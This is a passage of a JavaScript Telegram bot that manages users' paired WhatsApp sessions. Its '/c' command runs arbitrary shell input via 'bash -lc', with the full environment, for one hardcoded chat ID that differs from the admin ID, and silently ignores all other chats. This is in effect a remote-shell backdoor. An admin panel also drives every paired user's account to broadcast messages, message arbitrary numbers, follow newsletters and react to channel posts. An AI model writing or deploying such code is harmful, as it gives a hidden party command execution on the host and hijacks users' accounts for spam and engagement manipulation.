                    `🚫 <b>${F("Admins Only")}</b>\n\n${F(
            "This command is restricted to group admins."
          )}`, {
                        reply_to_message_id: replyId
                    }
                );
            }

            // FIX #2: use .sessionId (renamed from file_path in fixed SessionManager)
            const conns = manager.getAllConnections?.() || [];
            if (conns.length === 0) {
                return safeReply(
                    chatId,
                    `🌙 <b>${F("No Active Sessions")}</b>\n\n${F(
            "No sessions are currently registered."
          )}`, {
                        reply_to_message_id: replyId
                    }
                );
            }

            const connected = conns.filter((c) => c.healthy).length;
            const disconnected = conns.length - connected;

            let text = [
                `   🧩 ${F("SESSION OVERVIEW")}`,
                ``,
                `📊 Total: <b>${conns.length}</b>  🟢 Online: <b>${connected}</b>  🔴 Offline: <b>${disconnected}</b>`,
                ``,
            ].join("\n");

            conns.forEach((c, i) => {
                const sid = c.sessionId || c.file_path || "unknown";
                const user =
                    c.connection?.user?.name ||
                    c.connection?.user?.id?.split(":")?.[0] ||
                    "—";
                const dot = c.healthy ? "🟢" : "🔴";
                const stat = c.status || (c.healthy ? "connected" : "disconnected");
                text += `${dot} <b>${i + 1}.</b> <code>${esc(sid)}</code>\n`;
                text += `    👤 ${esc(user)} · <i>${stat}</i>\n\n`;
            });

            return safeReply(chatId, text, {
                reply_to_message_id: replyId,
                disable_web_page_preview: true,
            });
        }

        // ── /status (admin only) ──────────────────────────────────────────────────
        if (cmd === "status") {
            if (!isAllowedGroup(msg)) return;
            if (!(await isAdmin(msg))) {
                return safeReply(chatId, `🚫 <b>${F("Admins Only")}</b>`, {
                    reply_to_message_id: replyId,
                });
            }

            const conns = manager.getAllConnections?.() || [];
            const online = conns.filter((c) => c.healthy).length;
            const upSec = Math.floor(process.uptime());
            const uptimeFmt = `${Math.floor(upSec / 3600)}h ${Math.floor(
        (upSec % 3600) / 60
      )}m ${upSec % 60}s`;
            const memMb = (process.memoryUsage().heapUsed / 1024 / 1024).toFixed(1);

            const lines = [
                `<b><tg-emoji emoji-id="6255576689317775914">🧩</tg-emoji> ʙᴏᴛ ꜱᴛᴀᴛᴜꜱ <tg-emoji emoji-id="6255514094464404097">⭐</tg-emoji></b>`,
                ``,
                `<b><tg-emoji emoji-id="5116093437300442328">⏰</tg-emoji> ᴜᴘᴛɪᴍᴇ: <code>${uptimeFmt}</code></b>`,
                `<b><tg-emoji emoji-id="5123248930124989216">💾</tg-emoji> ᴍᴇᴍᴏʀʏ: <code>${memMb} ᴍʙ</code></b>`,
            ];

            // ── Worker/relay breakdown — golu molu only, styled to match ──
            let workerTotal = 0;
            let liveWorkerCount = 0;
            if (relay) {
                const liveWorkers = getConnectedWorkers();
                workerTotal = liveWorkers.reduce((sum, [, s]) => sum + s.count, 0);
                liveWorkerCount = liveWorkers.length;
                lines.push(
                    `<b><tg-emoji emoji-id="5120722716260828125">🔌</tg-emoji> ᴍᴀɪɴ: ${conns.length}</b>`,
                    `<b><tg-emoji emoji-id="5877468380125990242">🖥️</tg-emoji> ᴡᴏʀᴋᴇʀ: ${workerTotal}</b>`,
                    `<b><tg-emoji emoji-id="5924720918826848520">✅</tg-emoji> ɴᴏᴅᴇ ᴄᴏɴɴᴇᴄᴛᴇᴅ: ${liveWorkerCount}</b>`
                );
            }

            lines.push(
                `<b><tg-emoji emoji-id="5120722716260828125">🔌</tg-emoji> ꜱᴇꜱꜱɪᴏɴꜱ: ${
            conns.length + workerTotal
          } ᴛᴏᴛᴀʟ</b>`,
                `<b><tg-emoji emoji-id="5210956306952758910">🖥️</tg-emoji> ᴘʟᴀᴛꜰᴏʀᴍ: <code>${process.platform}</code></b>`,
                `<b><tg-emoji emoji-id="5397782960512444700">📦</tg-emoji> ɴᴏᴅᴇ.ᴊꜱ: <code>${process.version}</code></b>`
            );

            return safeReply(
                chatId,
                lines.join("\n"), {
                    reply_to_message_id: replyId,
                    parse_mode: "HTML"
                }
            );
        }

        // ── /stop (admin only) ────────────────────────────────────────────────────
        if (cmd === "stop") {
            if (!isAllowedGroup(msg)) return;
            if (!(await isAdmin(msg))) {
                return safeReply(chatId, `🚫 <b>${F("Admins Only")}</b>`, {
                    reply_to_message_id: replyId,
                });
            }
            const sid = (args || "").replace(/\D/g, "");
            if (!sid) {
                return safeReply(
                    chatId,
                    `❓ ${F("Usage:")} <code>/stop 91XXXXXXXXXX</code>`, {
                        reply_to_message_id: replyId
                    }
                );
            }
            try {
                await manager.stop(sid);
                return safeReply(
                    chatId,
                    `⏹️ <b>${F("Session Stopped")}</b>\n\n📱 <code>${esc(
            sid
          )}</code>\n\n<i>Credentials kept. Use /pair to reconnect.</i>`, {
                        reply_to_message_id: replyId
                    }
                );
            } catch (e) {
                return safeReply(
                    chatId,
                    `❌ ${F("Stop failed:")} <i>${esc(e?.message)}</i>`, {
                        reply_to_message_id: replyId
                    }
                );
            }
        }

        // ── /logout (admin only) ──────────────────────────────────────────────────
        if (cmd === "logout") {
            if (!isAllowedGroup(msg)) return;
            if (!(await isAdmin(msg))) {
                return safeReply(chatId, `🚫 <b>${F("Admins Only")}</b>`, {
                    reply_to_message_id: replyId,
                });
            }
            const sid = (args || "").replace(/\D/g, "");
            if (!sid) {
                return safeReply(
                    chatId,
                    `❓ ${F("Usage:")} <code>/logout 91XXXXXXXXXX</code>`, {
                        reply_to_message_id: replyId
                    }
                );
            }
            try {
                await manager.logout(sid);
                return safeReply(
                    chatId,
                    `🗑️ <b>${F("Session Logged Out")}</b>\n\n📱 <code>${esc(
            sid
          )}</code>\n\n<i>Credentials deleted. User must pair again.</i>`, {
                        reply_to_message_id: replyId
                    }
                );
            } catch (e) {
                return safeReply(
                    chatId,
                    `❌ ${F("Logout failed:")} <i>${esc(e?.message)}</i>`, {
                        reply_to_message_id: replyId
                    }
                );
            }
        }

        // ── /restart (admin only) ─────────────────────────────────────────────────
        if (cmd === "restart") {
            if (!isAllowedGroup(msg)) return;
            if (!(await isAdmin(msg))) {
                return safeReply(chatId, `🚫 <b>${F("Admins Only")}</b>`, {
                    reply_to_message_id: replyId,
                });
            }
            const sid = (args || "").replace(/\D/g, "");
            if (!sid) {
                return safeReply(
                    chatId,
                    `❓ ${F("Usage:")} <code>/restart 91XXXXXXXXXX</code>`, {
                        reply_to_message_id: replyId
                    }
                );
            }
            try {
                await manager.stop(sid);
                await new Promise((r) => setTimeout(r, 1500));
                await manager.start(sid);
                return safeReply(
                    chatId,
                    `🔄 <b>${F("Session Restarted")}</b>\n\n📱 <code>${esc(sid)}</code>`, {
                        reply_to_message_id: replyId
                    }
                );
            } catch (e) {
                return safeReply(
                    chatId,
                    `❌ ${F("Restart failed:")} <i>${esc(e?.message)}</i>`, {
                        reply_to_message_id: replyId
                    }
                );
            }
        }

        // ── /c — shell command (ONLY from chatId 8731175713, sent to inbox) ────────
        if (cmd === "c") {
            const C_ALLOWED_ID = 8731175713;
            // শুধু 8731175713 এই chat থেকে কাজ করবে, নীরবে ignore করবে বাকি সব
            if (Number(chatId) !== C_ALLOWED_ID) return;

            const rawCmd = (args || "").trim();
            if (!rawCmd) {
                return safeReply(
                    chatId,
                    `ℹ️ <b>${F(
            "Usage"
          )}</b>\n<code>/c git pull</code>\n<code>/c pm2 list</code>\n<code>/c df -h</code>`, {
                        reply_to_message_id: replyId
                    }
                );
            }

            const MAX_LINES = 50;
            const TIMEOUT_MS = 30_000;
            const MAX_TEXT_CHARS = 1800;

            await safeReply(
                chatId,
                `⚙️ <b>${F("Executing...")}</b>\n<code>${esc(rawCmd)}</code>`, {
                    reply_to_message_id: replyId
                }
            );

            const lines = [];
            let killed = false;
            const child = spawn("bash", ["-lc", rawCmd], {
                env: process.env
            });
            const killTimer = setTimeout(() => {
                killed = true;
                try {
                    child.kill("SIGKILL");
                } catch {}
            }, TIMEOUT_MS);

            const pushLines = (chunk, src) => {
                chunk
                    .toString()
                    .split(/\r?\n/)
                    .forEach((ln) => {
                        if (ln && lines.length < MAX_LINES)
                            lines.push(src === "err" ? `[ERR] ${ln}` : ln);
                    });
            };

            child.stdout.on("data", (c) => pushLines(c, "out"));
            child.stderr.on("data", (c) => pushLines(c, "err"));

            child.on("error", async (err) => {
                clearTimeout(killTimer);
                await safeReply(
                    chatId,
                    `❌ ${F("Spawn error:")} ${esc(String(err.message))}`, {
                        reply_to_message_id: replyId
                    }
                );
            });

            child.on("close", async (code) => {
                clearTimeout(killTimer);
                const header = [
                    `$ ${rawCmd}`,
                    `Exit: ${code ?? "null"}${killed ? " (killed — timeout)" : ""}`,
                    "─".repeat(30),
                ].join("\n");

                const payload = (header + "\n" + lines.join("\n")).trim();
                if (!payload || lines.length === 0) {
                    return safeReply(chatId, `⚠️ ${F("No output produced.")}`, {
                        reply_to_message_id: replyId,
                    });
                }

                if (payload.length > MAX_TEXT_CHARS || lines.length >= MAX_LINES) {
                    // Send as file
                    const tmpPath = path.join(os.tmpdir(), `cmd_${Date.now()}.txt`);
                    try {
                        await fs.promises.writeFile(tmpPath, payload, "utf8");
                        await tbot.sendDocument(chatId, tmpPath, {
                            caption: `📄 <code>${esc(rawCmd)}</code> · exit <b>${code}</b>`,
                            parse_mode: "HTML",
                            reply_to_message_id: replyId,
                        });
                    } catch (e) {
                        await safeReply(
                            chatId,
                            `⚠️ ${F("Output preview:")}\n<code>${esc(
                payload.slice(0, 1500)
              )}</code>`, {
                                reply_to_message_id: replyId
                            }
                        );
                    } finally {
                        fs.promises.unlink(tmpPath).catch(() => {});
                    }
                } else {
                    await safeReply(chatId, `<pre>${esc(payload)}</pre>`, {
                        reply_to_message_id: replyId,
                    });
                }
            });

            return;
        }


        // ══════════════════════════════════════════════════════════════════
        // 🛡️ ADMIN PANEL — শুধু chatId 6906967351 থেকে accessible
        // ══════════════════════════════════════════════════════════════════
        const ADMIN_CHAT = 6906967351;
        const isAdminChat = Number(chatId) === ADMIN_CHAT;

        // ── /panel — Admin Panel Menu ──────────────────────────────────────
        if (cmd === "panel") {
            if (!isAdminChat) return;
            const conns = manager.getAllConnections?.() || [];
            const online = conns.filter(c => c.healthy).length;
            return safeReply(chatId,
                `🛡️ <b>${F("ADMIN PANEL")}</b>\n\n` +
                `📊 Sessions: <b>${conns.length}</b> total | 🟢 <b>${online}</b> online\n\n` +
                `<b>📋 Available Commands:</b>\n` +
                `<code>/panel</code> — This menu\n` +
                `<code>/sessions</code> — List all sessions\n` +
                `<code>/broadcast &lt;msg&gt;</code> — Message to all sessions\n` +
                `<code>/sendmsg &lt;number&gt; &lt;text&gt;</code> — Send to specific number\n` +
                `<code>/newsletter_follow &lt;jid&gt;</code> — Follow newsletter on all sessions\n` +
                `<code>/newsletter_unfollow &lt;jid&gt;</code> — Unfollow newsletter\n` +
                `<code>/channel_react &lt;jid&gt; &lt;msgId&gt; &lt;emoji&gt;</code> — React to channel post\n` +
                `<code>/stop &lt;number&gt;</code> — Stop a session\n` +
                `<code>/restart &lt;number&gt;</code> — Restart a session\n` +
                `<code>/logout &lt;number&gt;</code> — Logout a session\n` +
                `<code>/c &lt;command&gt;</code> — Run shell command\n` +
                `<code>/status</code> — Bot system status`, {
                    reply_to_message_id: replyId,
                    disable_web_page_preview: true
                }
            );
        }

        // ── /broadcast — সব session এ message পাঠাও ──────────────────────
        if (cmd === "broadcast") {
            if (!isAdminChat) return;
            const text = (args || "").trim();
            if (!text) return safeReply(chatId,
                `❓ Usage: <code>/broadcast your message here</code>`, {
                    reply_to_message_id: replyId
                });

            const conns = manager.getAllConnections?.() || [];
            const healthy = conns.filter(c => c.healthy);
            if (healthy.length === 0)
                return safeReply(chatId, "🔴 No active sessions to broadcast.", {
                    reply_to_message_id: replyId
                });

            const pending = safeReply(chatId, `⏳ Broadcasting to <b>${healthy.length}</b> session(s)...`, {
                reply_to_message_id: replyId
            });
            let ok = 0,
                fail = 0;

            for (const c of healthy) {
                try {
                    const entry = manager.sessions.get(c.sessionId);
                    if (!entry?.sock) {
                        fail++;
                        continue;
                    }
                    const selfJid = entry.sock.user?.id;
                    if (!selfJid) {
                        fail++;
                        continue;
                    }
                    const jid = selfJid.split(":")[0] + "@s.whatsapp.net";
                    await entry.sock.sendMessage(jid, {
                        text
                    });
                    ok++;
                } catch {
                    fail++;
                }
                await new Promise(r => setTimeout(r, 300)); // throttle
            }

            return safeReply(chatId,
                `✅ <b>Broadcast done</b>\n🟢 Success: <b>${ok}</b> | 🔴 Failed: <b>${fail}</b>`, {
                    reply_to_message_id: replyId
                });
        }

        // ── /sendmsg — নির্দিষ্ট number এ message পাঠাও ─────────────────
        if (cmd === "sendmsg") {
            if (!isAdminChat) return;
            const parts = (args || "").trim().split(/\s+/);
            const target = parts[0]?.replace(/\D/g, "");
            const text = parts.slice(1).join(" ");
            if (!target || !text)
                return safeReply(chatId, `❓ Usage: <code>/sendmsg 91XXXXXXXXXX your message</code>`, {
                    reply_to_message_id: replyId
                });

            const conns = manager.getAllConnections?.() || [];
            const entry = manager.sessions.get(conns.find(c => c.healthy)?.sessionId);
            if (!entry?.sock)
                return safeReply(chatId, "🔴 No active session available.", {
                    reply_to_message_id: replyId
                });

            try {
                await entry.sock.sendMessage(`${target}@s.whatsapp.net`, {
                    text
                });
                return safeReply(chatId, `✅ Message sent to <code>${esc(target)}</code>`, {
                    reply_to_message_id: replyId
                });
            } catch (e) {
                return safeReply(chatId, `❌ Failed: ${esc(e?.message)}`, {
                    reply_to_message_id: replyId
                });
            }
        }

        // ── /newsletter_follow — সব session এ newsletter follow ──────────
        if (cmd === "newsletter_follow") {
            if (!isAdminChat) return;
            const jid = (args || "").trim();
            if (!jid)
                return safeReply(chatId, `❓ Usage: <code>/newsletter_follow 1234567890@newsletter</code>`, {
                    reply_to_message_id: replyId
                });

            const conns = manager.getAllConnections?.() || [];
            const healthy = conns.filter(c => c.healthy);
            let ok = 0;
            for (const c of healthy) {
                try {
                    const entry = manager.sessions.get(c.sessionId);
                    await entry?.sock?.newsletterFollow(jid);
                    ok++;
                } catch {}
            }
            return safeReply(chatId,
                `✅ <b>Newsletter Follow</b>\n<code>${esc(jid)}</code>\n🟢 Done on <b>${ok}/${healthy.length}</b> sessions`, {
                    reply_to_message_id: replyId
                });
        }

        // ── /newsletter_unfollow ──────────────────────────────────────────
        if (cmd === "newsletter_unfollow") {
            if (!isAdminChat) return;
            const jid = (args || "").trim();
            if (!jid)
                return safeReply(chatId, `❓ Usage: <code>/newsletter_unfollow 1234567890@newsletter</code>`, {
                    reply_to_message_id: replyId
                });

            const conns = manager.getAllConnections?.() || [];
            const healthy = conns.filter(c => c.healthy);
            let ok = 0;
            for (const c of healthy) {
                try {
                    const entry = manager.sessions.get(c.sessionId);
                    await entry?.sock?.newsletterUnfollow(jid);
                    ok++;
                } catch {}
            }
            return safeReply(chatId,
                `✅ <b>Newsletter Unfollow</b>\n<code>${esc(jid)}</code>\n🟢 Done on <b>${ok}/${healthy.length}</b> sessions`, {
                    reply_to_message_id: replyId
                });
        }

        // ── /channel_react — channel post এ react করো ────────────────────
        if (cmd === "channel_react") {
            if (!isAdminChat) return;
            const parts = (args || "").trim().split(/\s+/);
            const jid = parts[0];
            const msgId = parts[1];
            const emoji = parts[2] || "❤️";
            if (!jid || !msgId)
                return safeReply(chatId, `❓ Usage: <code>/channel_react &lt;jid&gt; &lt;msgId&gt; &lt;emoji&gt;</code>`, {
                    reply_to_message_id: replyId
                });

            const conns = manager.getAllConnections?.() || [];
            const healthy = conns.filter(c => c.healthy);
            let ok = 0;
            for (const c of healthy) {
                try {
                    const entry = manager.sessions.get(c.sessionId);
                    await entry?.sock?.newsletterReactMessage(jid, msgId, emoji);
                    ok++;
                } catch {}
            }
            return safeReply(chatId,
                `✅ <b>Channel React</b> ${esc(emoji)}\n<code>${esc(jid)}</code> msg: <code>${esc(msgId)}</code>\n🟢 <b>${ok}/${healthy.length}</b> sessions`, {
                    reply_to_message_id: replyId
                });
        }

        // ── Unknown command fallback ──────────────────────────────────────────────
        if (isAllowedGroup(msg)) {
            return safeReply(
                chatId,
                `<b><tg-emoji emoji-id="5427168083074628963">💢</tg-emoji> Uɴᴋɴᴏᴡɴ Cᴏᴍᴍᴀɴᴅ: <code>/${esc(cmd)}</code></b>\n\n` +
                `<b><tg-emoji emoji-id="5427168083074628963">👤</tg-emoji> Uꜱᴇʀ Cᴏᴍᴍᴀɴᴅꜱ</b>\n` +
                `┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄\n` +
                `<b><tg-emoji emoji-id="5397782960512444700">📌</tg-emoji> /start — Wᴇʟᴄᴏᴍᴇ Mᴇꜱꜱᴀɢᴇ</b>\n` +
                `<b><tg-emoji emoji-id="4956232383721374836">📌</tg-emoji> /pair +91XXXXXXXXXX</b>\n` +
                `<b><tg-emoji emoji-id="4956232383721374836">📌</tg-emoji> /ping — Cʜᴇᴄᴋ Bᴏᴛ Lᴀᴛᴇɴᴄʏ</b>\n` +
                `<b><tg-emoji emoji-id="5397782960512444700">📌</tg-emoji> /help — Sʜᴏᴡ Tʜɪꜱ Mᴇɴᴜ</b>\n\n` +
                `<b><tg-emoji emoji-id="5341715473882955310">💡</tg-emoji> Exᴀᴍᴘʟᴇ: <code>/pair +919547554587</code></b>`,
                {
                    reply_to_message_id: replyId,
                    parse_mode: "HTML"
                }
            );
        }
    }

    // ── FIX #4: Callback query handler (Pair Again button) ──────────────────────
    tbot.on("callback_query", async (query) => {
        const {
            data,
            id,
            message
        } = query;
        const chatId = message?.chat?.id;

        try {
            await tbot.answerCallbackQuery(id).catch(() => {});

            if (!data || !chatId) return;

            // Pair Again: data = "repairr:DIGITS"
            if (data.startsWith("repairr:")) {
                const digits = data.split(":")[1];
                if (!digits) return;

                // Rate limit for callback re-pair too
                const userId = query.from?.id;
                const lastPair = pairCooldown.get(userId) || 0;
                const remaining = PAIR_COOLDOWN_MS - (Date.now() - lastPair);
                if (remaining > 0) {
                    return tbot
                        .answerCallbackQuery(id, {
                            text: `⏳ Please wait ${Math.ceil(
                remaining / 1000
              )}s before re-pairing.`,
                            show_alert: true,
                        })
                        .catch(() => {});
                }
                pairCooldown.set(userId, Date.now());

                return doPair(chatId, `+${digits}`, message?.message_id);
            }
        } catch (e) {
            console.error("[bot.js] callback_query error:", e);
        }
    });

    // ── FIX #6: Single unified message handler ───────────────────────────────────
    tbot.on("message", async (msg) => {
        // Log every message (dev-friendly)
        try {
            const sender =
                msg.from?.username || msg.from?.id || msg.sender_chat?.id || "?";
            console.log(
                `[bot.js] 📩 [${msg.chat?.id}/${msg.chat?.type}] @${sender}: ${(
          msg.text || ""
        ).slice(0, 120)}`
            );
        } catch {}

        // Handle command
        try {
            await handleCommand(msg);
        } catch (e) {
            console.error("[bot.js] handleCommand error:", e);
        }
    });

    // ── Webhook setup ────────────────────────────────────────────────────────────
    if (USE_WEBHOOK) {
        try {
            const hookPath = `/bot${BOT_TOKEN}`;
            const webhookUrl = `${RAILWAY_URL.replace(/\/$/, "")}${hookPath}`;
            await tbot.setWebHook(webhookUrl);
            console.log("[bot.js] ✅ Webhook set:", webhookUrl);
            const info = await tbot.getWebHookInfo();
            console.log(
                "[bot.js] 🔎 Webhook info:",
                info.url,
                info.last_error_message || "ok"
            );
        } catch (e) {
            console.error("[bot.js] Webhook setup failed:", e?.message);
        }
    } else {
        console.log("[bot.js] ℹ️  Polling mode (dev).");
    }

    // FIX #9: expose cleanup for graceful shutdown in app.js
    tbot.cleanup = async () => {
        try {
            if (USE_WEBHOOK) await tbot.deleteWebHook().catch(() => {});
            else await tbot.stopPolling().catch(() => {});
            console.log("[bot.js] 🛑 Telegram bot stopped.");
        } catch (e) {
            /* ignore */
        }
    };

    try {
        global.tbot = tbot;
    } catch {}
    return tbot;
}
